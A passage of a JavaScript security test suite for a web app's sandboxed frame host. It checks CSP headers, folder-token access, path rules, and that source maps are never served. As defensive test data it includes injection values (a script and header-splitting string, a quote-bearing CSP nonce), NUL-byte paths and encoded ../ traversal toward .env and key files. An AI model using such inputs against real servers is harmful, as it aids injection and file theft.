  ok(gateOf(Array.isArray(S.CSP_EXCEPTIONS)) && S.CSP_EXCEPTIONS.length === 0, 'scripts/scratch.mjs CSP_EXCEPTIONS is EMPTY — the design and mail frames report nothing, so every chrome suite ends with zero reports unexcused');
  const walk = (d) => fs.readdirSync(path.join(REPO, d), { withFileTypes: true }).flatMap((e) => e.isDirectory() ? walk(path.join(d, e.name)) : /\.js$/.test(e.name) ? [path.join(d, e.name)] : []);
  const code = (t) => t.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
  const homes = ['server.js', ...walk('src')].filter((f) => /['"`]\/frame-host\b/.test(code(readRepo(f)))).sort();
  ok(JSON.stringify(homes) === JSON.stringify(['src/lib/design-canvas-model.js', 'src/lib/frame-host.js', 'src/mail-frame.js', 'src/server/frame-host.js']), 'the address `/frame-host` is written in the builders (design-canvas-model.js FRAME_HOST, mail-frame.js frameHostSrc, src/lib/frame-host.js hostAddress — lane frame-host-preview) and the route — nowhere else', homes);
  const pub = fs.readdirSync(path.join(REPO, 'public')).filter((f) => /frame-host/i.test(f) || (/\.html?$/.test(f) && fs.readFileSync(path.join(REPO, 'public', f), 'utf8').includes('document.write(d.html)')));
  ok(pub.length === 0, 'public/ carries no host document — express.static would serve it with NO header: a same-origin writer', pub.join(', '));
}

// ── ⑧ FOREIGN HTML IN THE FRAME HOST ──
console.log('⑧ foreign HTML in the frame host — the code editor\'s preview, an .eml body, a Word document\'s embedded HTML (lane frame-host-preview)');
{
  const FH = require(path.join(REPO, 'src/server/frame-host.js'));
  const MF = require(path.join(REPO, 'src/mail-frame.js'));
  const dirs = (v) => new Map(String(v || '').split(';').map((x) => x.trim().split(/\s+/)).filter((a) => a[0]).map(([d, ...x]) => [d, x]));
  const hostFails = (v) => {
    const d = dirs(v), out = [];
    if (!/^sandbox(\s|;)/.test(String(v || ''))) out.push('no sandbox first');
    if ((d.get('sandbox') || []).some((f) => /same-origin|top-navigation|popups|forms|downloads/.test(f))) out.push('a widening sandbox flag');
    if (d.has('report-uri') || d.has('report-to')) out.push('a frame policy reports');
    if (JSON.stringify(d.get('frame-ancestors') || null) !== JSON.stringify(["'self'"])) out.push('frame-ancestors is not \'self\'');
    return out;
  };
  const N = 'n'.repeat(24), TOK = 'T'.repeat(24), FOLDER = `http://vs.example/frame-host/f/${TOK}/`;
  const pv = FH.policyFor({ kind: 'preview' }), pvf = FH.previewPolicy(FOLDER);
  const eml = FH.policyFor({ kind: 'eml' }, { nonce: N }), emlP = FH.policyFor({ kind: 'eml', pictures: '1' }, { nonce: N }), docx = FH.policyFor({ kind: 'docx', pictures: '1' }, { nonce: N });
  ok(verdictOf([pv, pvf, eml, emlP, docx].every((v) => hostFails(v).length === 0)), 'preview / eml / docx: always a sandbox first, no widening flag (never allow-same-origin), no report-uri, frame-ancestors \'self\'', [pv, eml, docx].map(hostFails));
  const ps = dirs(pvf);
  ok(JSON.stringify(ps.get('sandbox')) === '["allow-scripts"]' && JSON.stringify(ps.get('default-src')) === `["'none'"]` && JSON.stringify(ps.get('script-src')) === JSON.stringify(["'unsafe-inline'", "'unsafe-eval'", FOLDER, 'https:']) && JSON.stringify(ps.get('connect-src')) === JSON.stringify([FOLDER, 'https:']) && gateOf(['style-src', 'img-src', 'font-src', 'media-src'].every((d) => (ps.get(d) || []).includes(FOLDER))) && ![...ps].some(([d, x]) => d !== 'frame-ancestors' && x.some((v) => v === "'self'" || v === '*' || v === 'http:' || v === 'https://*')),
    'preview = the page\'s own scripts (inline, eval), styles, data:/blob: pictures, https: libraries — and ITS FOLDER by its full address; never \'self\', never http: (the hub is no source), never *', pvf);
  ok(pv === pvf.split(` ${FOLDER}`).join('') && !pv.includes('/frame-host/f/') && FH.previewPolicy("http://x/frame-host/f/short/; script-src *") === pv && FH.previewPolicy(`http://h'/frame-host/f/${TOK}/`) === pv, 'preview without a folder (a remote file, a refused base) names no folder; a malformed folder address (a short token, a quote, a `;`) is never written into the policy');
  ok(eml === `sandbox allow-scripts; ${MF.cspFor({ nonce: N })}; frame-ancestors 'self'` && !eml.includes('https:') && gateOf(emlP.includes('img-src data: https:')) && docx === `sandbox allow-scripts; ${MF.cspFor({ nonce: N })}; frame-ancestors 'self'`, 'eml / docx = the mail frame\'s own policy (no network, data: pictures) with THIS response\'s nonce as the only script source; https: pictures only for eml with pictures=1 (docx never)', { eml, emlP, docx });
  ok(!eml.includes(FH.HOST_HASH) && verdictOf([{ kind: 'eml' }, { kind: 'docx' }].every((q) => FH.policyFor(q) === null && FH.policyFor(q, { nonce: 'short' }) === null && FH.policyFor(q, { nonce: "x'; script-src *" }) === null)), 'a quiet kind never carries the host\'s HASH (a byte-exact copy of the line in the document would match it) and never runs without its own nonce (none, too short, a quote ⇒ no policy)');
  const qd = FH.hostDocFor(N), qs = [...qd.matchAll(/<script nonce="([^"]+)">([\s\S]*?)<\/script>/g)];
  ok(qs.length === 1 && qs[0][1] === N && qs[0][2] === FH.HOST_JS && (qd.match(/<script/g) || []).length === 1 && FH.hostDocFor('') === FH.HOST_DOC, 'the quiet host document: the same ONE line, carrying the response\'s nonce');
  // the folder's path rule (PURE)
  const pathCases = [['a.css', 'a.css'], ['sub/b.png', 'sub/b.png'], ['x.MJS', 'x.MJS'], ['../x.css', null], ['.env', null], ['sub/.git/config', null], ['a/./b.css', null], ['a//b.css', null], ['key.pem', null], ['id_rsa', null], ['db.sqlite', null], ['', null], ['a\0.css', null]];
  const pathBad = pathCases.filter(([r, want]) => (FH.folderPathVerdict(r).rel || null) !== want);
  ok(pathBad.length === 0, `the folder serves a web file's path only: ${pathCases.length} cases — no .. / . / empty segment, no dot name (.env, .git), no key / database / extension-less file`, pathBad);
  const t0 = 1e12, a = FH.mintFolder('/fhp/a', t0), a2 = FH.mintFolder('/fhp/a', t0 + 1000), b = FH.mintFolder('/fhp/b', t0 + 1000);
  ok(gateOf(/^[A-Za-z0-9_-]{24}$/.test(a)) && a === a2 && a !== b && FH.folderOf(a, t0 + 2000).dir === '/fhp/a' && FH.folderOf(a, t0 + 2000 + FH.FOLDER_IDLE_MS + 1) === null && FH.folderOf('x'.repeat(24), t0) === null && FH.folderOf('short', t0) === null, 'a folder token: 24 random characters; the same live folder keeps its token; idle 30 min ⇒ gone; an unknown or malformed token ⇒ nothing');
  const first = FH.mintFolder('/fhp/cap-0', t0 + 5000);
  for (let i = 1; i <= FH.FOLDER_CAP; i++) FH.mintFolder(`/fhp/cap-${i}`, t0 + 5000 + i);
  ok(FH.folderOf(first, t0 + 6000 + FH.FOLDER_CAP) === null && !!FH.folderOf(FH.mintFolder(`/fhp/cap-${FH.FOLDER_CAP}`, t0 + 7000 + FH.FOLDER_CAP), t0 + 7001 + FH.FOLDER_CAP), `at most ${FH.FOLDER_CAP} folders live — the least recently used goes first`);
  // the client's addresses (src/lib/frame-host.js imports nothing)
  const W = await import(new URL(`data:text/javascript;base64,${Buffer.from(readRepo('src/lib/frame-host.js')).toString('base64')}`));
  let thrown = ''; try { W.hostAddress('app'); } catch (e) { thrown = e.message; }
  ok(W.hostAddress('preview', { base: '/a b/c&d' }) === '/frame-host?kind=preview&base=%2Fa%20b%2Fc%26d' && W.hostAddress('preview') === '/frame-host?kind=preview' && W.hostAddress('eml') === '/frame-host?kind=eml' && W.hostAddress('eml', { pictures: true }) === '/frame-host?kind=eml&pictures=1' && W.hostAddress('docx', { pictures: true }) === '/frame-host?kind=docx' && verdictOf(/no such frame kind/.test(thrown)), 'hostAddress: preview + its folder (encoded), eml (+ pictures), docx (never pictures); any other kind throws');
  // the route — server.js's own line, the REAL sign-in gate (the folder is a door: src/auth.js)
  const hostLine = SRV.split('\n').find((l) => l.startsWith("require('./src/server/frame-host.js').register(app);"));
  const FX = path.join(ROOT, 'fh-folder'), OUTSIDE = path.join(ROOT, 'fh-outside');
  fs.mkdirSync(path.join(FX, 'sub'), { recursive: true }); fs.mkdirSync(OUTSIDE, { recursive: true });
  fs.writeFileSync(path.join(FX, 'page.html'), '<p>page</p>'); fs.writeFileSync(path.join(FX, 'a.css'), 'p{color:red}'); fs.writeFileSync(path.join(FX, 'sub', 'd.json'), '{"d":1}');
  fs.writeFileSync(path.join(FX, '.env'), 'FHP_ENV_SECRET'); fs.writeFileSync(path.join(FX, 'key.pem'), 'FHP_PEM_SECRET'); fs.writeFileSync(path.join(OUTSIDE, 'o.css'), 'FHP_OUTSIDE_SECRET');
  fs.symlinkSync(path.join(OUTSIDE, 'o.css'), path.join(FX, 'link-out.css')); fs.symlinkSync(OUTSIDE, path.join(FX, 'dir-out'));
  const adir = path.join(ROOT, 'fh8-auth'); fs.mkdirSync(adir, { recursive: true });
  const auth = new Auth(adir, {}); auth.setPassword('pw-fh8-81');
  const app = express(); app.use(auth.middleware()); auth.registerRoutes(app);
  // B-3b03 (lane hub-loop-stalls): a REAL one-worker file pool, as server.js wires one — the frame host with no pool refuses by name
  const fhPool = new (require(path.join(REPO, 'src/safe-fs.js')).SafeFs)({ poolSize: 1, name: 'test-csp-report' }); app.locals.safeFs = fhPool;
  new Function('app', 'require', hostLine)(app, (m) => require(m.startsWith('./') ? path.join(REPO, m) : m));
  const srv = await new Promise((r) => { const x = app.listen(0, '127.0.0.1', () => r(x)); });
  const port = srv.address().port;
  const cookie = 'vs_token=' + auth.issueToken('test-csp-report-8');
  const req = (p, { method = 'GET', headers = {} } = {}) => new Promise((resolve) => { const r = http.request({ host: '127.0.0.1', port, path: p, method, headers: { accept: 'text/html', ...headers } }, (x) => { let d = ''; x.on('data', (c) => { d += c; }); x.on('end', () => resolve({ status: x.statusCode, headers: x.headers, text: d })); }); r.end(); });
  const csp = (r) => r.headers['content-security-policy'] || '';
  const e1 = await req('/frame-host?kind=eml', { headers: { cookie } }), e2 = await req('/frame-host?kind=eml&pictures=1', { headers: { cookie } }), d1 = await req('/frame-host?kind=docx', { headers: { cookie } });
  const nonceOf = (r) => (/'nonce-([A-Za-z0-9_-]+)'/.exec(csp(r)) || [])[1];
  ok(gateOf([e1, e2, d1].every((r) => r.status === 200 && nonceOf(r) && r.text === FH.hostDocFor(nonceOf(r)) && csp(r) === FH.policyFor({ kind: r === d1 ? 'docx' : 'eml', pictures: r === e2 ? '1' : undefined }, { nonce: nonceOf(r) }) && /no-store/.test(r.headers['cache-control'] || ''))) && new Set([e1, e2, d1].map(nonceOf)).size === 3,
    'GET /frame-host?kind=eml|docx: the host document whose ONE script carries a nonce made for THAT response (three answers, three nonces), the same nonce the only script source of its header; no-store', [e1, e2, d1].map(csp));
  const p0 = await req('/frame-host?kind=preview', { headers: { cookie } });
  ok(p0.status === 200 && csp(p0) === FH.policyFor({ kind: 'preview' }) && p0.text === FH.HOST_DOC, 'GET /frame-host?kind=preview (no base — a remote file): the host with the preview policy, no folder', csp(p0));
  const nav = await req(`/frame-host?kind=preview&base=${encodeURIComponent(FX)}`, { headers: { cookie } });
  const tok = (/^\/frame-host\/f\/([A-Za-z0-9_-]{24})\/$/.exec(nav.headers.location || '') || [])[1];
  const nav2 = await req(`/frame-host?kind=preview&base=${encodeURIComponent(FX + '/')}`, { headers: { cookie } });
  ok(nav.status === 302 && !!tok && nav2.headers.location === nav.headers.location && verdictOf(/no-store/.test(nav.headers['cache-control'] || '')), 'GET /frame-host?kind=preview&base=<a local folder> (signed in) ⇒ 302 to /frame-host/f/<token>/ — the folder\'s own address; the same folder keeps its token', { status: nav.status, location: nav.headers.location });
  const marked = await req(`/frame-host?kind=preview&base=${encodeURIComponent(FX)}&w=0123456789abcdef01234567`, { headers: { cookie } }), odd = await req(`/frame-host?kind=preview&base=${encodeURIComponent(FX)}&w=${encodeURIComponent('x"><script>\r\nA: b')}`, { headers: { cookie } });
  ok(marked.headers.location === `${nav.headers.location}?w=0123456789abcdef01234567` && odd.headers.location === nav.headers.location, 'the mark of the write goes along to the folder\'s address (the host asks by it); anything else in its place does not', [marked.headers.location, odd.headers.location]);
  const refusedBases = await Promise.all(['sub', path.join(FX, 'nope'), path.join(FX, 'a.css'), '/dev/null\0x'].map((b) => req(`/frame-host?kind=preview&base=${encodeURIComponent(b)}`, { headers: { cookie } })));
  ok(verdictOf(refusedBases.every((r) => r.status === 200 && !r.headers.location && csp(r) === FH.policyFor({ kind: 'preview' }))), 'a base that is not an absolute local folder (relative, missing, a file, a NUL) ⇒ no token: the host with no folder', refusedBases.map((r) => r.status));
  const anonNav = await req(`/frame-host?kind=preview&base=${encodeURIComponent(path.join(FX, 'sub'))}`);
  ok(anonNav.status === 302 && verdictOf(/\/login$/.test(anonNav.headers.location || '')), 'no cookie ⇒ the sign-in gate on the base navigation (a token is minted for a signed-in navigation only)', anonNav.headers.location);
  const F = `/frame-host/f/${tok}/`, own = `http://127.0.0.1:${port}${F}`;
  const hostDoc = await req(F), css = await req(F + 'a.css'), json = await req(F + 'sub/d.json'), page = await req(F + 'page.html');
  ok(hostDoc.status === 200 && hostDoc.text === FH.HOST_DOC && csp(hostDoc) === FH.previewPolicy(own), 'GET /frame-host/f/<token>/ WITHOUT a cookie (the opaque frame sends none — measured): the host document, the preview policy naming THIS folder by its full address', csp(hostDoc));
  ok(css.status === 200 && css.text === 'p{color:red}' && json.status === 200 && json.text === '{"d":1}' && gateOf([css, json, page].every((r) => r.headers['access-control-allow-origin'] === '*' && csp(r) === FH.previewPolicy(own) && r.headers['x-content-type-options'] === 'nosniff')) && page.status === 200,
    'the folder\'s files answer (a stylesheet, a json under sub/, a sibling page) — CORS-open for the opaque frame, each under the preview policy (a sibling page the preview navigates to is sandboxed the same way)', { css: css.status, json: json.status, page: page.status });
  const refused = await Promise.all(['.env', 'key.pem', 'link-out.css', 'dir-out/o.css', 'nope.css', 'sub'].map((p) => req(F + p)));
  ok(verdictOf(refused.every((r) => r.status === 404 && !/SECRET/.test(r.text) && r.headers['access-control-allow-origin'] === '*')), 'never answered: .env (a dot name), key.pem (not a web file), a symlink OUT of the folder (file and folder), a missing file, a folder — 404, never the bytes', refused.map((r) => r.status));
  // B-7f0b (r1317): an encoded ../ out is a dot segment — the sign-in gate refuses it by name before any door (src/path-dot-segment.js)
  const encOut = await Promise.all(['..%2Ffh-outside%2Fo.css', 'sub%2F..%2F..%2Ffh-outside%2Fo.css'].map((p) => req(F + p)));
  ok(verdictOf(encOut.every((r) => r.status === 400 && /path_dot_segment/.test(r.text) && !/SECRET/.test(r.text))), 'an encoded ../ out of the folder: refused by name at the sign-in gate (a dot segment is never a door), never the bytes', encOut.map((r) => r.status));
  const otherTok = await req(`/frame-host/f/${'Z'.repeat(24)}/a.css`), badTok = await req('/frame-host/f/short/a.css'), anonApi = await req('/frame-host/f/short/a.css', { headers: { accept: 'application/json' } }), post = await req(F + 'a.css', { method: 'POST', headers: { cookie: '' } });
  ok(otherTok.status === 404 && badTok.status === 302 && anonApi.status === 401 && verdictOf([401, 403].includes(post.status)), 'an unknown token ⇒ 404; a malformed one is no door (the gate: /login, 401); a POST to the folder ⇒ the gate — the door is GET only', { other: otherTok.status, bad: badTok.status, api: anonApi.status, post: post.status });
  await new Promise((c) => srv.close(c)); fhPool.close();
  ok(verdictOf(/if \(req\.method === 'GET' && \/\^\\\/frame-host\\\/f\\\/\[A-Za-z0-9_-\]\{24\}\\\/\/\.test\(p\)\) return next\(\);/.test(readRepo('src/door.js'))), 'src/door.js (the door class: lifted verbatim out of src/auth.js by B3a): the folder door is GET + /frame-host/f/<24 token characters>/ exactly (no prefix, no other method)');
  // THE CENSUS — every frame src/lib makes for foreign HTML: no `allow-same-origin`, no srcdoc — a site only with a reason row
  const libFiles = fs.readdirSync(path.join(REPO, 'src/lib')).filter((f) => f.endsWith('.js')).map((f) => `src/lib/${f}`);
  // B-7e49: code() is a pure function of the text — memoized by the text, so each file is stripped once, not twice a census
  // and again for every mutant's census over all of src/lib (a mutant's changed text is a new key, stripped on its own)
  const codeOf = new Map();
  const code = (t) => { let c = codeOf.get(t); if (c === undefined) { c = t.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '').replace(/\s\/\/ .*$/gm, ''); codeOf.set(t, c); } return c; };
  const SAME_ORIGIN_OK = [
    ['src/lib/doc-window-ui.js', 'the doc window\'s PRINT frame: NO allow-scripts (nothing in it runs) — same-origin only so this window waits for the owner\'s own document\'s fonts and pictures and calls its print()'],
  ];
  const SRCDOC_OK = [
    ['src/lib/design-canvas.js', 1, 'the canvas core\'s fallback writer — the PUBLISHED page\'s viewer (its own policy, the page /p/<id>); the app\'s Design window hands writeFrame'],
    ['src/lib/design-canvas-model.js', 1, 'Print all\'s inner artboard frames — written INSIDE the host\'s design document, so they inherit the HOST\'s design policy, never the app page\'s'],
    ['src/lib/doc-window-ui.js', 1, 'the doc window\'s print frame — no scripts; the owner\'s own document'],
  ];
  const srcdocSites = (t) => { const c = code(t); return [...c.matchAll(/([A-Za-z_$][\w$]*)\.srcdoc\s*=(?!=)/g)].filter((m) => m[1] !== 'rec').length + (c.match(/setAttribute\(\s*['"]srcdoc['"]/g) || []).length + (c.match(/\ssrcdoc="\$\{/g) || []).length; };
  const census = (texts) => {
    const red = [];
    for (const [f, t] of texts) {
      const so = code(t).includes('allow-same-origin'), soRow = SAME_ORIGIN_OK.find((r) => r[0] === f);
      if (so && !soRow) red.push(`${f}: allow-same-origin with no reason row`);
      if (!so && soRow) red.push(`${f}: a dead allow-same-origin row`);
      const n = srcdocSites(t), sdRow = SRCDOC_OK.find((r) => r[0] === f);
      if (n !== (sdRow ? sdRow[1] : 0)) red.push(`${f}: ${n} srcdoc site(s), ${sdRow ? sdRow[1] : 0} allowed`);
    }
    return red;
  };
  const TEXTS = new Map(libFiles.map((f) => [f, readRepo(f)]));
  const red8 = census(TEXTS);
  ok(red8.length === 0, `the census over ${libFiles.length} src/lib files: allow-same-origin only where a reason row names it (${SAME_ORIGIN_OK.length}: ${SAME_ORIGIN_OK.map((r) => r[0].replace('src/lib/', '')).join(', ')}); srcdoc only where one does (${SRCDOC_OK.map((r) => r[0].replace('src/lib/', '') + ' ' + r[1]).join(', ')})`, red8);
  const FRAMES = [['src/lib/code-editor.js', "writeFrame(this._previewIframe, src, hostAddress('preview', { base: dir }));", "setAttribute('sandbox', 'allow-scripts')"], ['src/lib/file-viewer.js', "writeFrame(frame, mail.htmlBody, hostAddress('eml', { pictures }));", "setAttribute('sandbox', 'allow-scripts')"], ['src/lib/docx-viewer.js', "writeFrame(f, ALTCHUNK_CSP + html, hostAddress('docx'));", "setAttribute('sandbox', 'allow-scripts')"]];
  ok(verdictOf(FRAMES.every(([f, w, s]) => TEXTS.get(f).includes(w) && TEXTS.get(f).includes(s) && (TEXTS.get(f).match(/writeFrame\(/g) || []).length === 1 && /import \{ writeFrame, hostAddress \} from '\.\/frame-host\.js';/.test(TEXTS.get(f)))), 'the three frames: each one writeFrame through the host\'s address for its kind (preview + its folder, eml + pictures, docx), sandbox="allow-scripts" — the ONE writer (src/lib/frame-host.js), never a second', FRAMES.map(([f]) => f));
  const mutate = (f, from, to) => { const t = TEXTS.get(f); const m = t.replace(from, to); return m === t ? null : census(new Map([...TEXTS, [f, m]])); };
  const M1 = mutate('src/lib/code-editor.js', "this._previewIframe.setAttribute('sandbox', 'allow-scripts');", "this._previewIframe.setAttribute('sandbox', 'allow-scripts allow-same-origin');");
  ok(gateOf(M1) && verdictOf(M1.some((x) => /code-editor\.js: allow-same-origin/.test(x))), 'MUTANT (allow-same-origin back on the preview) ⇒ RED', M1);
  const M2 = [
    mutate('src/lib/code-editor.js', "writeFrame(this._previewIframe, src, hostAddress('preview', { base: dir }));", 'this._previewIframe.srcdoc = src;'),
    mutate('src/lib/file-viewer.js', "writeFrame(frame, mail.htmlBody, hostAddress('eml', { pictures }));", 'frame.srcdoc = mail.htmlBody;'),
    mutate('src/lib/docx-viewer.js', "writeFrame(f, ALTCHUNK_CSP + html, hostAddress('docx'));", 'f.srcdoc = ALTCHUNK_CSP + html;'),
  ];
  ok(verdictOf(M2.every((r, i) => r && r.some((x) => x.startsWith(FRAMES[i][0]) && /srcdoc site/.test(x)))), 'MUTANTS (srcdoc back on the preview, the .eml body, the altChunk) ⇒ RED, each by its file', M2);
  const M3 = mutate('src/lib/doc-window-ui.js', "f.setAttribute('sandbox', 'allow-same-origin allow-modals');", "f.setAttribute('sandbox', 'allow-modals');");
  ok(gateOf(M3) && gateOf(M3.some((x) => /dead allow-same-origin row/.test(x))) && gateOf(census(new Map([...TEXTS, ['src/lib/new-viewer.js', "const f = document.createElement('iframe'); f.setAttribute('sandbox', ''); f.srcdoc = html;"]])).some((x) => /new-viewer\.js: 1 srcdoc/.test(x))) && census(new Map([...TEXTS, ['src/lib/new-viewer.js', '// a comment naming allow-same-origin and f.srcdoc = x stays quiet\n']])).length === 0,
    'CONTROLS: a reason row whose site is gone is RED (dead); a NEW viewer\'s srcdoc frame is RED; a comment naming either stays quiet');
}

// ── ⑨ THE SOURCE MAP IS SERVED TO NOBODY ──
console.log('⑨ the source map beside the bundle is served to nobody (lane vault-chip-zone-errors)');
{
  const SP_PATH = path.join(REPO, 'src/server/static-public.js');
  const SP = require(SP_PATH);
  const staticLine = SRV.split('\n').find((l) => l.startsWith("app.use(require('./src/server/static-public.js').create("));
  const at = (needle) => SRV.indexOf(needle);
  ok(!!staticLine && gateOf(/\.create\(path\.join\(__dirname, 'public'\)\)\);/.test(staticLine)) && at("app.get(['/', '/index.html']") < at(staticLine) && at(staticLine) < at('registerWebdav(app, { tokens: mountTokens });') && !/express\.static\(/.test(SRV), 'server.js serves public/ through static-public.js ONLY (no bare express.static), after the index route, before WebDAV', staticLine);
  ok(gateOf(['/bundle.js.map', '/a/b.MAP', '/bundle.js%2Emap', '/bundle.js%2emap'].every(SP.buildOnly)) && !['/bundle.js', '/map', '/x.map/y', '/style.css'].some(SP.buildOnly) && gateOf(SP.buildOnly('/x%E0%A4%A.map')) && !SP.buildOnly('/x%E0%A4%A'), 'buildOnly: a *.map path, judged decoded (%2E is a dot), any case; a malformed escape is judged as sent');
  const MAP_BYTES = '{"version":3,"sources":["../src/client.js"],"mappings":"SECRET-MAP-BYTES"}';
  const serve = async (mod) => {
    const dir = path.join(ROOT, 'static-' + Math.random().toString(16).slice(2)); fs.mkdirSync(path.join(dir, 'public'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'public', 'index.html'), '<!doctype html><html><head><link rel="stylesheet" href="/style.css"></head><body><script src="/bundle.js"></script></body></html>');
    fs.writeFileSync(path.join(dir, 'public', 'style.css'), 'b{}'); fs.writeFileSync(path.join(dir, 'public', 'bundle.js'), 'var x=1;');
    fs.writeFileSync(path.join(dir, 'public', 'bundle.js.map'), MAP_BYTES); fs.writeFileSync(path.join(dir, 'public', 'mermaid.js'), 'export default 1;');
    const app = express();
    const req = (m) => (m === './src/server/static-public.js' ? mod : require(m.startsWith('./') ? path.join(REPO, m) : m));
    new Function('app', 'require', 'path', 'fs', '__dirname', 'cspReports', `${indexRoute}\n${staticLine}`)(app, req, path, fs, dir, { header: () => ['X-Probe', '1'] });
    app.get('/dav/notes.map', (q, r) => r.type('text').send('a later route keeps its own .map path'));
    const srv = await new Promise((r) => { const s = app.listen(0, '127.0.0.1', () => r(s)); });
    return { port: srv.address().port, dir, close: () => new Promise((c) => srv.close(c)) };
  };
  const P = await serve(SP);
  const js = await get(P.port, '/bundle.js'), css = await get(P.port, '/style.css'), page = await get(P.port, '/');
  ok(js.status === 200 && js.text === 'var x=1;' && css.status === 200, 'GET /bundle.js and /style.css: 200, the files (the static door still serves public/)', { js: js.status, css: css.status });
  const tries = ['/bundle.js.map', '/bundle.js%2Emap', '/bundle.js%2emap', '/x/../bundle.js.map', '/./bundle.js.map'];
  const got = []; for (const p of tries) { const r = await get(P.port, p); got.push({ p, status: r.status, leak: (r.text || '').includes('SECRET-MAP-BYTES') }); }
  ok(verdictOf(got.every((g) => g.status === 404 && !g.leak)), `GET ${tries.join(' · ')}: 404 each, never the map's bytes (the file IS in public/)`, got);
  const later = await get(P.port, '/dav/notes.map');
  ok(later.status === 200 && verdictOf(/keeps its own/.test(later.text)), 'a later route\'s own .map path still answers (a WebDAV file, a proxied page)', later.status);
  ok(page.status === 200 && gateOf(/bundle\.js\?v=\d+/.test(page.text)) && !/\.map/.test(page.text), 'the page names the bundle with its ?v= stamp and no map', page.text.slice(0, 200));
  // A SCRIPT WITH A SANITIZER IS SERVED UNDER ITS OWN STAMP (lane csp-mermaid-sites r2): a `?v=` naming another build ⇒ a
  // redirect to the file's own — the index route's stamp — so the address a CSP report names is the bytes that ran
  const own = (/bundle\.js\?v=(\d+)/.exec(page.text) || [])[1], mown = String(Math.floor(fs.statSync(path.join(P.dir, 'public', 'mermaid.js')).mtimeMs));
  const r9 = {};
  for (const [k, p] of [['stale', '/mermaid.js?v=1'], ['fresh', `/mermaid.js?v=${mown}`], ['bare', '/mermaid.js'], ['bstale', '/bundle.js?v=1'], ['bfresh', `/bundle.js?v=${own}`], ['css', '/style.css?v=1']]) { const r = await get(P.port, p); r9[k] = { status: r.status, location: r.headers && r.headers.location, cache: r.headers && r.headers['cache-control'], text: r.text.slice(0, 40) }; }
  ok(r9.stale.status === 302 && r9.stale.location === `/mermaid.js?v=${mown}` && gateOf(/no-store/.test(r9.stale.cache || '')) && r9.bstale.status === 302 && r9.bstale.location === `/bundle.js?v=${own}`
    && r9.fresh.status === 200 && r9.fresh.text === 'export default 1;' && r9.bare.status === 200 && r9.bfresh.status === 200 && r9.css.status === 200,
    `a script with a sanitizer under ANOTHER build's ?v= ⇒ 302 to its own, no-store (/mermaid.js?v=1 → ${r9.stale.location}; /bundle.js?v=1 → the index route's ?v=); its own ?v=, no ?v=, another file (style.css?v=1) ⇒ served as before`, r9);
  await P.close();
  const cut = fs.readFileSync(SP_PATH, 'utf8').replace('return (req, res, next) => (buildOnly(req.path) || ROADS_RE.test(req.path) ? next() : PF.of(publicDir)', 'return (req, res, next) => (ROADS_RE.test(req.path) ? next() : PF.of(publicDir)');
  const M = await serve(load(SP_PATH, cut));
  const leak = await get(M.port, '/bundle.js.map');
  ok(cut !== fs.readFileSync(SP_PATH, 'utf8') && leak.status === 200 && verdictOf(leak.text.includes('SECRET-MAP-BYTES')), 'MUTANT (the guard cut: express.static alone) ⇒ RED — GET /bundle.js.map answers 200 with the map', leak.status);
  await M.close();
}

fs.rmSync(ROOT, { recursive: true, force: true }); // the reports this suite made ON PURPOSE (its own exit check reads scratch roots)
// B-9d93 (主开发 r11764 F2): WHO sends the frame rule. The app page, both forms' sign-in page (src/auth.js, src/interface/signin.js) by
// FRAMED_HERE; the arrival page (src/write-origin.js) in its own policy with the same ancestors. The published pages, the frame host
// and the design page are OTHER documents with their own policies: none of them names the rule (untouched; ⑦ reads the frame host's
// answer whole). The desktop bridge is a socket, not a document.
{
  const walkF = (d) => fs.readdirSync(path.join(REPO, d), { withFileTypes: true }).flatMap((e) => e.isDirectory() ? walkF(path.join(d, e.name)) : /\.js$/.test(e.name) ? [path.join(d, e.name)] : []);
  // comment LINES dropped, never a guessed block span: a «/*» inside a line comment (server.js names «/api/file/serve/*») would
  // erase the code after it up to the next «*/» — the class test-spend-paths and test-hub-start-failures record
  const codeF = (t) => t.split('\n').filter((l) => !/^\s*(?:\/\/|\*|\/\*)/.test(l)).join('\n');
  const senders = ['server.js', ...walkF('src')].filter((f) => f !== 'src/app-csp.js' && /\bFRAMED_HERE\b/.test(codeF(readRepo(f)))).sort();
  ok(JSON.stringify(senders) === JSON.stringify(['server.js', 'src/auth.js', 'src/interface/signin.js']), 'B-9d93 F2: the frame rule is sent by the app page (server.js), the sign-in page (src/auth.js) and the piped form\'s sign-in page (src/interface/signin.js) — and by nothing else', senders);
  const WO = require(path.join(REPO, 'src/write-origin.js'));
  ok(gateOf(/frame-ancestors 'self'/.test(WO.ARRIVAL_CSP)) && verdictOf(/default-src 'none'/.test(WO.ARRIVAL_CSP)), 'B-9d93 F2: the arrival page (F3) carries the same ancestors in its own enforcing policy, and loads nothing', WO.ARRIVAL_CSP);
  const others = ['src/server/published-pages.js', 'src/server/frame-host.js', 'src/routes/design.js'];
  ok(others.every((f) => !/FRAMED_HERE|app-csp\.js/.test(codeF(readRepo(f)))), 'B-9d93 F2: the published pages, the frame host and the design page keep their own policies — none takes the app page\'s frame rule', others);
}

console.log(fail ? `\nFAILED (${pass} passed, ${fail} failed)` : `\nALL PASS (${pass})`);
process.exit(fail ? 1 : 0);
